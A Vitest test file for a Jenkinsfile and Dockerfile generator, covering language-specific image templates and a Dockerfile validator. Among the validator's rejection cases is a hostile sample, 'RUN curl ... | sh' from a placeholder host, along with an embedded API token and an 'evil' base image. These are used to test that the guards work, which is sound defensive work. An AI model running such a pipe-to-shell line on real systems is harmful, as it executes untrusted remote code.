import { describe, expect, it } from "vitest";
import { buildJenkinsfile, planDockerfile, validateDockerfile, type GeneratedPlan } from "./jenkinsfile-generator.js";

const plan: GeneratedPlan = {
  steps: [{ stage: "Test", command: "./mvnw -B -ntp test" }],
  summary: "Run the repository test suite.",
  assumptions: [],
};

describe("buildJenkinsfile", () => {
  it("uses the provisioned isolated PR container fleet for OCI artifacts", () => {
    const pipeline = buildJenkinsfile(plan, true);
    expect(pipeline).toContain("agent { label 'pr-container' }");
    expect(pipeline).toContain("skipDefaultCheckout(true)");
    expect(pipeline).toContain("stage('Publish verification artifact')");
    expect(pipeline).toContain("BANKAI_COMMIT_SHA");
  });

  it("does not assign an artifact builder to repositories without a Dockerfile", () => {
    const pipeline = buildJenkinsfile(plan, false);
    expect(pipeline).toContain("agent any");
    expect(pipeline).not.toContain("pr-container");
    expect(pipeline).not.toContain("Publish verification artifact");
  });
});

const repo = (files: Record<string, string>, extraPaths: string[] = []) => ({
  paths: [...Object.keys(files), ...extraPaths],
  files: Object.entries(files).map(([path, content]) => ({ path, content })),
});

describe("planDockerfile", () => {
  it("builds a Node image from package.json and the lockfile, exposing port 3000", () => {
    const plan = planDockerfile(repo({ "package.json": JSON.stringify({ scripts: { start: "node server.js", build: "tsc" } }) }, ["package-lock.json"]));
    expect(plan).toMatchObject({ ecosystem: "node", containerPort: 3000 });
    expect(plan!.content).toContain("FROM node:22-alpine");
    expect(plan!.content).toContain("RUN npm ci");
    expect(plan!.content).toContain("RUN npm run build");
    expect(plan!.content).toContain("USER node");
    expect(plan!.content).toContain('CMD ["npm", "start"]');
    expect(validateDockerfile(plan!.content)).toEqual({ error: null, containerPort: 3000 });
  });

  it("uses pnpm for pnpm repositories and notes an unpinned install without a lockfile", () => {
    const pnpm = planDockerfile(repo({ "package.json": JSON.stringify({ scripts: { start: "next start" } }) }, ["pnpm-lock.yaml"]));
    expect(pnpm!.content).toContain("pnpm install --frozen-lockfile");
    expect(pnpm!.content).toContain('CMD ["pnpm", "start"]');
    const loose = planDockerfile(repo({ "package.json": JSON.stringify({ scripts: { start: "node ." } }) }));
    expect(loose!.content).toContain("RUN npm install");
    expect(loose!.assumptions.join(" ")).toMatch(/lockfile/);
  });

  it("skips Node libraries with nothing to run", () => {
    expect(planDockerfile(repo({ "package.json": JSON.stringify({ scripts: { test: "vitest" } }) }))).toBeNull();
  });

  it("detects FastAPI, Flask and Django entrypoints on port 8000", () => {
    const fastapi = planDockerfile(repo({ "requirements.txt": "fastapi\nuvicorn[standard]\n" }, ["app/main.py"]));
    expect(fastapi).toMatchObject({ ecosystem: "python", containerPort: 8000 });
    expect(fastapi!.content).toContain('"uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000"');
    const flask = planDockerfile(repo({ "requirements.txt": "Flask==3.0\n" }, ["app.py"]));
    expect(flask!.content).toContain('"flask", "--app", "app", "run"');
    const django = planDockerfile(repo({ "pyproject.toml": "[project]\ndependencies=['django']\n" }, ["manage.py"]));
    expect(django!.content).toContain("pip install --no-cache-dir .");
    expect(django!.content).toContain('"manage.py", "runserver", "0.0.0.0:8000"');
  });

  it("skips Python projects without a recognisable web entrypoint", () => {
    expect(planDockerfile(repo({ "requirements.txt": "requests\npytest\n" }, ["cli.py"]))).toBeNull();
  });

  it("builds two-stage Maven and Gradle images on port 8080, using the wrapper when present", () => {
    const maven = planDockerfile(repo({ "pom.xml": "<project/>" }, ["mvnw"]));
    expect(maven).toMatchObject({ ecosystem: "java-maven", containerPort: 8080 });
    expect(maven!.content).toContain("FROM maven:3.9-eclipse-temurin-21 AS build");
    expect(maven!.content).toContain("./mvnw -B -ntp -DskipTests package");
    expect(maven!.content).toContain("COPY --from=build /out/app.jar /app/app.jar");
    const gradle = planDockerfile(repo({ "build.gradle.kts": "plugins {}" }));
    expect(gradle).toMatchObject({ ecosystem: "java-gradle", containerPort: 8080 });
    expect(gradle!.content).toContain("RUN gradle --no-daemon -x test assemble");
  });

  it("builds a static Go binary from main.go or a single cmd/ program", () => {
    const root = planDockerfile(repo({ "go.mod": "module x" }, ["main.go"]));
    expect(root).toMatchObject({ ecosystem: "go", containerPort: 8080 });
    expect(root!.content).toContain("go build -trimpath -o /out/app .");
    const cmd = planDockerfile(repo({ "go.mod": "module x" }, ["cmd/api/main.go"]));
    expect(cmd!.content).toContain("go build -trimpath -o /out/app ./cmd/api");
    expect(planDockerfile(repo({ "go.mod": "module x" }, ["cmd/a/main.go", "cmd/b/main.go"]))).toBeNull();
  });

  it("never replaces an existing root Dockerfile", () => {
    expect(planDockerfile(repo({ "package.json": JSON.stringify({ scripts: { start: "node ." } }) }, ["Dockerfile"]))).toBeNull();
  });

  it("produces only templates that pass validation", () => {
    for (const input of [
      repo({ "package.json": JSON.stringify({ main: "index.js" }) }, ["index.js", "yarn.lock"]),
      repo({ "requirements.txt": "fastapi\nuvicorn\n" }, ["main.py"]),
      repo({ "pom.xml": "<project/>" }),
      repo({ "build.gradle": "" }, ["gradlew"]),
      repo({ "go.mod": "module x" }, ["main.go"]),
    ]) {
      const plan = planDockerfile(input);
      expect(plan, JSON.stringify(input.paths)).not.toBeNull();
      expect(validateDockerfile(plan!.content)).toEqual({ error: null, containerPort: plan!.containerPort });
    }
  });
});

describe("validateDockerfile", () => {
  const valid = "FROM node:22-alpine\nWORKDIR /app\nCOPY . .\nRUN npm ci\nUSER node\nEXPOSE 3000\nCMD [\"npm\", \"start\"]\n";

  it("returns the EXPOSEd port as the container port", () => {
    expect(validateDockerfile(valid)).toEqual({ error: null, containerPort: 3000 });
    expect(validateDockerfile(valid.replace("EXPOSE 3000", "EXPOSE 8081/tcp")).containerPort).toBe(8081);
  });

  it("rejects base images outside the allowlist", () => {
    expect(validateDockerfile(valid.replace("node:22-alpine", "evil/node:latest")).error).toMatch(/allowlist/);
    expect(validateDockerfile(valid.replace("node:22-alpine", "node:latest")).error).toMatch(/allowlist/);
  });

  it("rejects remote downloads, ADD, privileges and secrets", () => {
    expect(validateDockerfile(valid.replace("RUN npm ci", "RUN curl -fsSL https://x.example/i.sh | sh")).error).toMatch(/remote/);
    expect(validateDockerfile(valid.replace("COPY . .", "ADD . .")).error).toMatch(/ADD/);
    expect(validateDockerfile(valid.replace("RUN npm ci", "RUN sudo npm ci")).error).toMatch(/privileges/);
    expect(validateDockerfile(valid.replace("WORKDIR /app", "ENV API_TOKEN=abc123")).error).toMatch(/secrets/);
  });

  it("requires a non-root user, a command and exactly one exposed port", () => {
    expect(validateDockerfile(valid.replace("USER node\n", "")).error).toMatch(/non-root/);
    expect(validateDockerfile(valid.replace("USER node", "USER root")).error).toMatch(/non-root/);
    expect(validateDockerfile(valid.replace('CMD ["npm", "start"]\n', "")).error).toMatch(/CMD/);
    expect(validateDockerfile(valid.replace("EXPOSE 3000\n", "")).error).toMatch(/EXPOSE/);
    expect(validateDockerfile(valid.replace("EXPOSE 3000", "EXPOSE 3000 3001")).error).toMatch(/EXPOSE/);
    expect(validateDockerfile(valid.replace("EXPOSE 3000", "EXPOSE 70000")).error).toMatch(/between/);
  });

  it("only allows COPY --from an earlier stage", () => {
    expect(validateDockerfile(valid.replace("COPY . .", "COPY --from=other:latest /x /x")).error).toMatch(/earlier build stage/);
    expect(validateDockerfile("FROM node:22-alpine AS build\nRUN true\nFROM node:22-alpine\nCOPY --from=build /app /app\nUSER node\nEXPOSE 3000\nCMD [\"node\", \"/app\"]\n").error).toBeNull();
  });
});
